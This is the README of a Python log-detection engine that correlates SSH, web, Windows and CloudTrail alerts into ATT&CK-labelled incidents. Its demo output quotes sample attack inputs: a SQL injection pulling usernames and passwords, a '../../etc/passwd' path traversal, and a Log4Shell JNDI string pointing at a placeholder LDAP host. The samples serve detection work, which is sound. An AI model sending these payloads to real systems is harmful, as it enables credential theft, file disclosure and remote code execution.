# log-detection-engine

[![tests](https://github.com/rrahulvenkat/log-detection-engine/actions/workflows/tests.yml/badge.svg)](https://github.com/rrahulvenkat/log-detection-engine/actions/workflows/tests.yml)

A small detection engine in plain Python 3.10+ (no dependencies). It reads
SSH, web server, Windows and AWS CloudTrail logs, turns every line into
one shared event format, runs independent detection rules over all of
them together, and links the alerts into incidents labelled with MITRE
ATT&CK techniques.

```
log files ──> parsers ──> LogEvents ──> rules ──> alerts ──> correlation ──> incidents
              (format     (one shared   (each rule            (by shared user/IP,
               detected)   format)       is a class)            time gaps, sequences)
```

## What it looks like

A made-up attack on a web shop behind a load balancer (the demo in
[web.py](detection_engine/web.py)): a scanner, SQL injection and path
traversal that got answers, a Log4Shell probe, and WordPress password
guessing that ends in a login. 52 requests become 10 alerts and 3
incidents:

```
$ log-detection-engine access.log --trust-proxy 10.0.0.2
access.log: web-access, 52 lines, 52 events, 0 unreadable

10 alerts -> 3 incidents

[CRITICAL] score 100 | 2026-11-27 14:05-14:05 | ip:198.51.100.99
  story:      Credential Access
  techniques: T1110
    14:05:20 high     5 failed logins from 198.51.100.99 in 20s
    14:05:45 critical 198.51.100.99 logged in after a brute-force attempt

[HIGH] score 94 | 2026-11-27 14:01-14:02 | ip:203.0.113.66
  story:      Reconnaissance -> Initial Access
  techniques: T1190, T1595.002, T1595.003
  sequence:   web recon then attack
    14:01:00 low      203.0.113.66 is using nikto (Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:0)
    14:01:09 low      sensitive-file from 203.0.113.66: GET /config.php.bak -> 404 (refused)
    14:01:19 medium   203.0.113.66 asked for 20 missing paths in 19s (e.g. /.env, /.git/HEAD, /admin)
    14:02:00 medium   sql-injection from 203.0.113.66: GET /products?id=3 UNION SELECT username,password FROM users-- -> 500 (server error: the input reached something)
    14:02:05 high     sql-injection from 203.0.113.66: GET /products?id=3 UNION SELECT username,password FROM users-- -> 200 (answered normally: check whether it worked, encoded 2x)
    14:02:20 high     path-traversal from 203.0.113.66: GET /download?file=../../etc/passwd -> 200 (answered normally: check whether it worked, encoded 2x)
    14:02:20 high     sensitive-file from 203.0.113.66: GET /download?file=../../etc/passwd -> 200 (answered normally: check whether it worked, encoded 2x)

[LOW] score 25 | 2026-11-27 14:02-14:02 | ip:198.51.100.77
  story:      Initial Access
  techniques: T1190
    14:02:30 medium   log4shell from 198.51.100.77: GET / with user agent ${jndi:ldap://203.0.113.200:1389/Exploit} -> 200 (in a header: the status can't tell if it worked)
```

The scanner's seven alerts become one incident, told as a story
(reconnaissance, then initial access) that matches a known sequence. The
password guesser is CRITICAL because it got in. Without
`--trust-proxy`, the guessing and the customers' logins would all be
blamed on the load balancer.

## What it detects

| Log | Parser | Detections |
|---|---|---|
| SSH (syslog `auth.log`) | `SyslogSSHParser` | brute force, login after brute force, login from a new IP |
| Web access logs (Apache/Nginx "combined") | `WebAccessParser` | SQL injection, path traversal, XSS, command injection, Log4Shell, Shellshock, sensitive files (rated by the response status), scanner tools, wordlist scanning, login-form brute force |
| Windows event XML (`wevtutil`) | `WindowsEventParser` | RDP brute force, cleared logs, new admins, suspicious services, encoded PowerShell |
| AWS CloudTrail (JSON lines) | `CloudTrailParser` | console login without MFA, sensitive actions (new keys, policies, logging turned off) |
| any | | unusual login volume and unusual hours, against each user's own baseline |

The rules don't care where an event came from: the same `BruteForceRule`
catches SSH, RDP, cloud console and website password guessing.

## Running it

```bash
pip install -e .                                        # from this folder
log-detection-engine access.log --trust-proxy 10.0.0.2  # or: python -m detection_engine ...
log-detection-engine auth.log security.xml --year 2026 --alerts
python -m detection_engine.web                      # the web demo: an attack on a shop
python -m detection_engine.windows                  # the Windows demo: an RDP intrusion
pytest                                              # or: python tests/test_engine.py
```

Each file's format is detected on its own, then events from every file go
through the rules together, so one attacker seen in two logs becomes one
incident. Exit codes: `0` nothing HIGH or above, `1` a HIGH or CRITICAL
incident, `2` an error.

`--trust-proxy` names your load balancers. Without it, `X-Forwarded-For`
is ignored, because from the internet it's a header anyone can type.

## Layout

| Module | What's in it |
|---|---|
| `events.py` | `LogEvent`, the shared format |
| `parsers.py` | `LogParser` (the shared parsing steps), SSH and CloudTrail parsers, `detect_parser()` |
| `rules.py` | `Rule`, `Alert`, `Severity`, `Timeline`, `DetectionEngine`, the core rules |
| `stats.py` | robust z-scores (median and MAD) for baselines |
| `baselines.py` | rules that learn what's normal per user |
| `correlation.py` | linking alerts (union-find), splitting by time gaps, risk scores, ATT&CK labels, sequences |
| `windows.py`, `web.py` | a parser and rules for each, with a demo and tests |
| `__main__.py` | the command line |

## Where it came from

I built this while learning Python, and the design is taught step by step
in my [python_learning_journey](https://github.com/rrahulvenkat/python_learning_journey)
lessons: [oop/](https://github.com/rrahulvenkat/python_learning_journey/tree/main/oop) (classes, inheritance, polymorphism) and
[statistics_and_baselines.py](https://github.com/rrahulvenkat/python_learning_journey/tree/main/fundamentals/statistics_and_baselines.py).
`events.py`, `parsers.py`, `rules.py` and `stats.py` started as **copies**
of the parts the engine needs, so the engine runs on its own and editing
a lesson can't break it. The copies are the engine's now: fix bugs here,
and expect the lessons and the engine to differ over time.

## Limits

- Every file is read into memory; it isn't built for gigabytes of logs.
- Real logs belong in `data/`, which is git-ignored (so is `*.log`).
- Access logs don't record POST bodies or most headers, so attacks sent
  there are invisible (see section 8 of `web.py`).
- Signatures catch the bulk of automated attacks, not a patient attacker.
- The demos use made-up logs (documentation and private IP ranges only).
  The rules haven't been measured against real traffic yet.
